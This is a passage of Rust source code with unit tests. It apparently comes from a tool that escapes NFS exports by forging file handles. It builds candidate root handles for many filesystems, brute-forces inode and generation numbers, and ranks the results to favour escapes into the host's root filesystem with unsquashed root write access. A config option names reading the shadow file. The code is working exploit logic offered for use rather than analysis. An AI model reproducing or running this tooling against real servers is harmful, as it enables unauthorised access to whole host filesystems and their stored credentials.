                existing.tree_top.v4_confirmed |= att.tree_top.v4_confirmed;
            }
        } else {
            let _ = seen.insert(key, deduped.len());
            deduped.push(att);
        }
    }

    deduped
}

fn version_count(att: &AnnotatedTreeTop) -> u8 {
    u8::from(att.tree_top.v3_confirmed) + u8::from(att.tree_top.v2_confirmed) + u8::from(att.tree_top.v4_confirmed)
}

/// Extract a filesystem identity from a handle for the default per-filesystem
/// dedup (`dedup_by_filesystem`; `--all-handles` skips it).
///
/// For UUID-based handles (`fsid_type` 6 or 7), returns the 16-byte UUID.
/// For the other fsid types (0-5), returns the raw fsid bytes.
/// Falls back to the full handle bytes for unknown formats.
fn extract_fs_identity(handle: &FileHandle) -> Vec<u8> {
    let data = handle.as_bytes();
    if data.len() < 4 || data.first().copied() != Some(0x01) {
        return data.to_vec();
    }
    let fsid_type = data.get(2).copied().unwrap_or(0);
    let Some(fsid_len) = fsid_len_for_type(fsid_type as usize) else {
        return data.to_vec();
    };
    let Some(fsid) = data.get(4..4 + fsid_len) else {
        return data.to_vec();
    };
    // Compound UUID (type 7): extract just the 16-byte UUID portion.
    if fsid_type == 7
        && fsid_len == 24
        && let Some(uuid) = fsid.get(8..24)
    {
        return uuid.to_vec();
    }
    fsid.to_vec()
}

/// Extract the generation value embedded in a seed handle's fileid section.
///
/// Supports four fileid layouts:
///   - `fileid_type` 1 (`INO32_GEN`) / 2 (`INO32_GEN_PARENT)`: 4-byte inode + 4-byte gen
///   - `fileid_type` 0x81 (`INO64_GEN`, XFS 64-bit): 8-byte inode + 4-byte gen
///   - `fileid_type` 0x4d (`BTRFS_WITHOUT_PARENT)`: objectid(8) + `root_objectid(8)` + gen(4)
///
/// Returns `None` for other fileid types or handles too short to contain a gen.
pub(crate) fn extract_seed_gen(handle: &FileHandle) -> Option<u32> {
    let data = handle.as_bytes();
    if data.len() < 8 {
        return None;
    }
    let fileid_type = data.get(3).copied()?;
    let fsid_type = data.get(2).copied()?;
    let fsid_len = fsid_len_for_type(fsid_type as usize)?;
    match fileid_type {
        // INO32_GEN or INO32_GEN_PARENT: gen is 4 bytes after the 4-byte inode
        1 | 2 => {
            // Layout: [header(4)] [fsid(fsid_len)] [inode(4)] [gen(4)]
            let gen_offset = 4 + fsid_len + 4;
            let gen_bytes: [u8; 4] = data.get(gen_offset..gen_offset + 4)?.try_into().ok()?;
            Some(u32::from_le_bytes(gen_bytes))
        },
        // INO64_GEN (XFS 64-bit inodes): gen is 4 bytes after the 8-byte inode
        0x81 => {
            // Layout: [header(4)] [fsid(fsid_len)] [inode(8)] [gen(4)]
            let gen_offset = 4 + fsid_len + 8;
            let gen_bytes: [u8; 4] = data.get(gen_offset..gen_offset + 4)?.try_into().ok()?;
            Some(u32::from_le_bytes(gen_bytes))
        },
        // BTRFS_WITHOUT_PARENT: gen follows objectid(8) + root_objectid(8)
        0x4d => {
            // Layout: [header(4)] [fsid(fsid_len)] [objectid(8)] [root_objectid(8)] [gen(4)]
            let gen_offset = 4 + fsid_len + 16;
            let gen_bytes: [u8; 4] = data.get(gen_offset..gen_offset + 4)?.try_into().ok()?;
            Some(u32::from_le_bytes(gen_bytes))
        },
        _ => None,
    }
}

/// Construct all escape candidates from the seed pool (Phase 2).
///
/// Steps:
///   0. Copy every seed as a candidate (server-given handles).
///   1. Extract generation values from seed handles.
///   2. Known filesystem-top candidates via `construct_root_candidates`.
///   3. BTRFS subvolume handles.
///   4. Filesystem-specific constructors (ZFS, EROFS, NILFS2, bcachefs, UDF, ISO9660).
///   5. Brute-force inode scan (skipped in fast mode).
///
/// Returns `(deduped_candidates, count_before_dedup)`.
pub(crate) fn construct_candidates(seeds: &[EscapeSeed], config: &PipelineConfig) -> (Vec<EscapeCandidate>, usize) {
    let mut all: Vec<EscapeCandidate> = Vec::new();

    let effective_btrfs_subvols = if config.fast { 2 } else { config.btrfs_subvols };

    for seed in seeds {
        let fh = &seed.handle;
        let seed_gen = extract_seed_gen(fh);

        // Step 0: Copy seed as-is into the candidate pool.
        all.push(EscapeCandidate { handle: fh.clone(), seed_source: seed.source.clone(), fs_type: FileHandleAnalyzer::fingerprint_fs(fh), label: format!("seed: {}", seed.source), inode_number: 0 });

        // Step 2: Known filesystem-top candidates (9 entries in the static table).
        let known = FileHandleAnalyzer::construct_root_candidates(fh);
        for er in &known {
            all.push(escape_result_to_candidate(er, &seed.source));
        }
        // If seed_gen is available, also try each known inode with the seed's generation.
        if let Some(seed_generation) = seed_gen {
            for &(inode, _) in &[(2u32, 0u32), (3, 0), (1, 0), (128, 0), (64, 0), (32, 0), (5, 5), (2, 1), (7, 0)] {
                let variants = FileHandleAnalyzer::construct_candidates_all_variants(fh, inode, seed_generation);
                for er in &variants {
                    all.push(escape_result_to_candidate(er, &seed.source));
                }
            }
        }

        // Step 3: BTRFS subvolume handles.
        let btrfs = FileHandleAnalyzer::construct_btrfs_subvol_handles(fh, effective_btrfs_subvols);
        for er in &btrfs {
            all.push(escape_result_to_candidate(er, &seed.source));
        }

        // Step 4: Filesystem-specific constructors.
        let fs_specific: Vec<EscapeResult> = [
            FileHandleAnalyzer::construct_zfs_root_handle(fh),
            FileHandleAnalyzer::construct_erofs_root_handle(fh, 36),
            FileHandleAnalyzer::construct_nilfs2_root_handles(fh),
            FileHandleAnalyzer::construct_bcachefs_root_handle(fh),
            FileHandleAnalyzer::construct_udf_root_candidates(fh),
            FileHandleAnalyzer::construct_iso9660_root_candidates(fh),
        ]
        .into_iter()
        .flatten()
        .collect();

        for er in &fs_specific {
            all.push(escape_result_to_candidate(er, &seed.source));
        }

        // Step 5: Brute-force inode scan (skipped in fast mode).
        if !config.fast {
            // 5a: Dense low-inode sweep: inodes 1-5, gens 0-5
            for inode in 1..=5 {
                for generation in 0..=5 {
                    let candidates = FileHandleAnalyzer::construct_candidates_all_variants(fh, inode, generation);
                    for er in &candidates {
                        all.push(escape_result_to_candidate(er, &seed.source));
                    }
                }
                // Also try seed_gen if available and > 5 (not already covered)
                if let Some(seed_generation) = seed_gen
                    && seed_generation > 5
                {
                    let candidates = FileHandleAnalyzer::construct_candidates_all_variants(fh, inode, seed_generation);
                    for er in &candidates {
                        all.push(escape_result_to_candidate(er, &seed.source));
                    }
                }
            }

            // 5b: Wide inode sweep: inodes 6..max_root_scan, gen=0
            for inode in 6..=config.max_root_scan {
                let candidates = FileHandleAnalyzer::construct_candidates_all_variants(fh, inode, 0);
                for er in &candidates {
                    all.push(escape_result_to_candidate(er, &seed.source));
                }
                // Also try seed_gen if available
                if let Some(seed_generation) = seed_gen
                    && seed_generation > 0
                {
                    let candidates = FileHandleAnalyzer::construct_candidates_all_variants(fh, inode, seed_generation);
                    for er in &candidates {
                        all.push(escape_result_to_candidate(er, &seed.source));
                    }
                }
            }
        }
    }

    let count_before_dedup = all.len();

    // Dedup by handle bytes, keeping the first occurrence (highest-quality seed wins
    // because seeds are ordered by quality in Phase 1).
    let mut seen: HashSet<Vec<u8>> = HashSet::new();
    all.retain(|c| seen.insert(c.handle.as_bytes().to_vec()));

    (all, count_before_dedup)
}

/// Convert an `EscapeResult` from the `file_handle` constructors into an `EscapeCandidate`.
fn escape_result_to_candidate(er: &EscapeResult, seed_source: &str) -> EscapeCandidate {
    EscapeCandidate { handle: er.root_handle.clone(), seed_source: seed_source.to_owned(), fs_type: er.fs_type, label: er.label.clone(), inode_number: er.inode_number }
}

// --- Tests for new pipeline types and functions ---

#[cfg(test)]
mod pipeline_tests {
    use super::*;

    // --- rootfs_score tests ---

    #[test]
    fn rootfs_score_tier1_only() {
        // proc + sys = 15 + 15 = 30
        assert_eq!(rootfs_score(&["proc", "sys"]), 30);
    }

    #[test]
    fn rootfs_score_tier2_only() {
        // etc + bin + usr = 5 + 5 + 5 = 15
        assert_eq!(rootfs_score(&["etc", "bin", "usr"]), 15);
    }

    #[test]
    fn rootfs_score_six_tier2() {
        // Six tier-2 names = 6 * 5 = 30
        assert_eq!(rootfs_score(&["etc", "bin", "usr", "var", "lib", "home"]), 30);
    }

    #[test]
    fn rootfs_score_empty() {
        assert_eq!(rootfs_score(&[]), 0);
    }

    #[test]
    fn rootfs_score_mixed_tiers() {
        // proc(15) + sys(15) + etc(5) + bin(5) = 40
        assert_eq!(rootfs_score(&["proc", "sys", "etc", "bin"]), 40);
    }

    #[test]
    fn rootfs_score_unknown_names_ignored() {
        // "data" and "backup" are not in either tier
        assert_eq!(rootfs_score(&["data", "backup", "etc"]), 5);
    }

    // --- score_tree_top tests ---

    /// Helper: build a `VerifiedTreeTop` with the given handle bytes and flags.
    fn make_tree_top(handle_bytes: &[u8], v3: bool, v2: bool, v4: bool, os_escape: bool) -> VerifiedTreeTop {
        VerifiedTreeTop {
            candidate: EscapeCandidate { handle: FileHandle::from_bytes(handle_bytes), seed_source: "test".to_owned(), fs_type: FsType::Ext4, label: "test".to_owned(), inode_number: 2 },
            v3_confirmed: v3,
            v2_confirmed: v2,
            v4_confirmed: v4,
            uid: 0,
            gid: 0,
            rootfs_score: if os_escape { 30 } else { 0 },
            rootfs_dirs: Vec::new(),
            os_escape,
            access_rank: AccessRank::Unknown,
        }
    }

    #[test]
    fn score_tree_top_compound_uuid_v3_os_escape() {
        // fsid_type=7 (compound UUID) -> 100, fileid_type=1 -> 15, v3 -> +10, os_escape -> +200
        let tt = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0, 0, 0, 0], true, false, false, true);
        assert_eq!(score_tree_top(&tt), 100 + 15 + 10 + 200);
    }

    #[test]
    fn score_tree_top_uuid_only_v2_no_escape() {
        // fsid_type=6 -> 50, fileid_type=2 -> 20, v2 -> +5, no os_escape
        let tt = make_tree_top(&[0x01, 0x00, 0x06, 0x02, 0, 0, 0, 0], false, true, false, false);
        assert_eq!(score_tree_top(&tt), 50 + 20 + 5);
    }

    #[test]
    fn score_tree_top_pseudo_root_v4() {
        // fsid_type=1 -> 0, fileid_type=0 -> 5, v4 -> +5
        let tt = make_tree_top(&[0x01, 0x00, 0x01, 0x00, 0, 0, 0, 0], false, false, true, false);
        assert_eq!(score_tree_top(&tt), 10); // fsid=1->0 + fileid=0->5 + v4->5
    }

    #[test]
    fn score_tree_top_all_versions() {
        // fsid_type=7 -> 100, fileid_type=1 -> 15, v3+v2+v4 -> 10+5+5=20
        let tt = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0, 0, 0, 0], true, true, true, false);
        assert_eq!(score_tree_top(&tt), 100 + 15 + 20);
    }

    #[test]
    fn score_tree_top_btrfs_fileid() {
        // fsid_type=7 -> 100, fileid_type=0x4d -> 10, v3 -> +10
        let tt = make_tree_top(&[0x01, 0x00, 0x07, 0x4d, 0, 0, 0, 0], true, false, false, false);
        assert_eq!(score_tree_top(&tt), 100 + 10 + 10);
    }

    #[test]
    fn score_tree_top_access_rank_bonus() {
        // Same handle, different access ranks should produce different scores.
        let mut tt_squash = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0, 0, 0, 0], true, false, false, true);
        tt_squash.access_rank = AccessRank::AllSquash; // value 1 -> +5
        let mut tt_root = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0, 0, 0, 0], true, false, false, true);
        tt_root.access_rank = AccessRank::RootSquashRo; // value 2 -> +10
        let mut tt_nosquash = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0, 0, 0, 0], true, false, false, true);
        tt_nosquash.access_rank = AccessRank::NoSquashRw; // value 6 -> +30

        assert_eq!(score_tree_top(&tt_squash), 100 + 15 + 10 + 5 + 200);
        assert_eq!(score_tree_top(&tt_root), 100 + 15 + 10 + 10 + 200);
        assert_eq!(score_tree_top(&tt_nosquash), 100 + 15 + 10 + 30 + 200);
        assert!(score_tree_top(&tt_nosquash) > score_tree_top(&tt_root));
        assert!(score_tree_top(&tt_root) > score_tree_top(&tt_squash));
    }

    // --- dedup_and_filter tests ---

    #[test]
    fn dedup_merges_version_flags() {
        let handle = vec![0x01, 0x00, 0x07, 0x01, 0xAA, 0xBB, 0xCC, 0xDD];
        let tt1 = VerifiedTreeTop {
            candidate: EscapeCandidate { handle: FileHandle::from_bytes(&handle), seed_source: "src1".to_owned(), fs_type: FsType::Ext4, label: "label1".to_owned(), inode_number: 2 },
            v3_confirmed: true,
            v2_confirmed: false,
            v4_confirmed: false,
            uid: 0,
            gid: 0,
            rootfs_score: 0,
            rootfs_dirs: Vec::new(),
            os_escape: false,
            access_rank: AccessRank::Unknown,
        };
        let tt2 = VerifiedTreeTop {
            candidate: EscapeCandidate { handle: FileHandle::from_bytes(&handle), seed_source: "src2".to_owned(), fs_type: FsType::Ext4, label: "label2".to_owned(), inode_number: 2 },
            v3_confirmed: false,
            v2_confirmed: true,
            v4_confirmed: true,
            uid: 65534,
            gid: 65534,
            rootfs_score: 0,
            rootfs_dirs: Vec::new(),
            os_escape: false,
            access_rank: AccessRank::Unknown,
        };

        let result = dedup_and_filter(vec![tt1, tt2], &HashSet::new());
        assert_eq!(result.len(), 1);
        assert!(result[0].v3_confirmed);
        assert!(result[0].v2_confirmed);
        assert!(result[0].v4_confirmed);
        // First credential wins
        assert_eq!(result[0].uid, 0);
    }

    #[test]
    fn dedup_removes_known_boundaries() {
        let boundary = vec![0x01, 0x00, 0x07, 0x00, 0xAA, 0xBB, 0xCC, 0xDD];
        let escape = vec![0x01, 0x00, 0x07, 0x01, 0xAA, 0xBB, 0xCC, 0xDD];

        let tt_boundary = VerifiedTreeTop {
            candidate: EscapeCandidate { handle: FileHandle::from_bytes(&boundary), seed_source: "mount".to_owned(), fs_type: FsType::Ext4, label: "boundary".to_owned(), inode_number: 0 },
            v3_confirmed: true,
            v2_confirmed: false,
            v4_confirmed: false,
            uid: 0,
            gid: 0,
            rootfs_score: 0,
            rootfs_dirs: Vec::new(),
            os_escape: false,
            access_rank: AccessRank::Unknown,
        };
        let tt_escape = VerifiedTreeTop {
            candidate: EscapeCandidate { handle: FileHandle::from_bytes(&escape), seed_source: "constructed".to_owned(), fs_type: FsType::Ext4, label: "escape".to_owned(), inode_number: 2 },
            v3_confirmed: true,
            v2_confirmed: false,
            v4_confirmed: false,
            uid: 0,
            gid: 0,
            rootfs_score: 0,
            rootfs_dirs: Vec::new(),
            os_escape: false,
            access_rank: AccessRank::Unknown,
        };

        let mut boundaries = HashSet::new();
        let _ = boundaries.insert(boundary.clone());

        let result = dedup_and_filter(vec![tt_boundary, tt_escape], &boundaries);
        assert_eq!(result.len(), 1);
        assert_eq!(result[0].candidate.handle.as_bytes(), &escape);
    }

    // --- extract_seed_gen tests ---

    #[test]
    fn extract_seed_gen_ino32_gen() {
        // fsid_type=0 (8-byte fsid), fileid_type=1 (INO32_GEN)
        // Layout: [header(4)] [fsid(8)] [inode(4)] [gen(4)]
        let mut handle = vec![0x01, 0x00, 0x00, 0x01]; // header
        handle.extend_from_slice(&[0; 8]); // fsid
        handle.extend_from_slice(&2u32.to_le_bytes()); // inode
        handle.extend_from_slice(&42u32.to_le_bytes()); // gen
        let fh = FileHandle::from_bytes(&handle);
        assert_eq!(extract_seed_gen(&fh), Some(42));
    }

    #[test]
    fn extract_seed_gen_fileid_root_returns_none() {
        // fileid_type=0 has no gen field
        let handle = vec![0x01, 0x00, 0x07, 0x00, 0, 0, 0, 0, 0, 0, 0, 0];
        let fh = FileHandle::from_bytes(&handle);
        assert_eq!(extract_seed_gen(&fh), None);
    }

    #[test]
    fn extract_seed_gen_short_handle_returns_none() {
        let fh = FileHandle::from_bytes(&[0x01, 0x00]);
        assert_eq!(extract_seed_gen(&fh), None);
    }

    // --- construct_candidates tests ---

    #[test]
    fn construct_candidates_produces_from_seed() {
        // A seed with fsid_type=7 (compound UUID, 24-byte fsid), fileid_type=0
        let mut seed_handle = vec![0x01, 0x00, 0x07, 0x00];
        seed_handle.extend_from_slice(&[0; 24]); // 24-byte fsid
        let seeds = vec![EscapeSeed { handle: FileHandle::from_bytes(&seed_handle), source: "test".to_owned(), is_root: true, nfs_version: None }];

        let config = PipelineConfig { fast: true, btrfs_subvols: 16, max_root_scan: 200, json: false, read_shadow: false, all_handles: false };
        let (candidates, before_dedup) = construct_candidates(&seeds, &config);

        // Must have at least the seed itself + known candidates + BTRFS + FS-specific
        assert!(!candidates.is_empty(), "must produce at least one candidate");
        assert!(before_dedup >= candidates.len(), "before_dedup must be >= deduped count");
        // The seed itself should be in the list
        assert!(candidates.iter().any(|c| c.handle.as_bytes() == seed_handle), "seed handle must be in candidates");
    }

    #[test]
    fn construct_candidates_fast_has_fewer_than_full() {
        let mut seed_handle = vec![0x01, 0x00, 0x07, 0x00];
        seed_handle.extend_from_slice(&[0; 24]);
        let seeds = vec![EscapeSeed { handle: FileHandle::from_bytes(&seed_handle), source: "test".to_owned(), is_root: true, nfs_version: None }];

        let fast_config = PipelineConfig { fast: true, btrfs_subvols: 16, max_root_scan: 200, json: false, read_shadow: false, all_handles: false };
        let full_config = PipelineConfig { fast: false, btrfs_subvols: 16, max_root_scan: 200, json: false, read_shadow: false, all_handles: false };

        let (fast_candidates, _) = construct_candidates(&seeds, &fast_config);
        let (full_candidates, _) = construct_candidates(&seeds, &full_config);

        assert!(fast_candidates.len() < full_candidates.len(), "fast mode ({}) must produce fewer candidates than full mode ({})", fast_candidates.len(), full_candidates.len());
    }

    // --- score_and_annotate tests ---

    #[test]
    fn score_and_annotate_sorts_descending() {
        let tt_high = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0, 0, 0, 0], true, true, true, true);
        let tt_low = make_tree_top(&[0x01, 0x00, 0x01, 0x00, 0, 0, 0, 0], false, false, true, false);

        let annotated = score_and_annotate(vec![tt_low, tt_high]);
        assert_eq!(annotated.len(), 2);
        assert!(annotated[0].score > annotated[1].score, "first must have higher score");
        assert!(annotated[0].tree_top.os_escape, "first must be the OS-ESCAPE handle");
    }

    #[test]
    fn annotate_tree_top_includes_os_escape_info() {
        let mut tt = make_tree_top(&[0x01, 0x00, 0x07, 0x01, 0xAA, 0xBB, 0xCC, 0xDD], true, false, false, true);
        tt.rootfs_dirs = vec!["proc".to_owned(), "sys".to_owned(), "etc".to_owned()];
        tt.rootfs_score = 35;

        let annotation = annotate_tree_top(&tt, 325);
        assert!(annotation.contains("rootfs dirs:"), "annotation must mention rootfs dirs");
        assert!(annotation.contains("proc"), "annotation must list proc");
        assert!(annotation.contains("sys"), "annotation must list sys");
    }
}
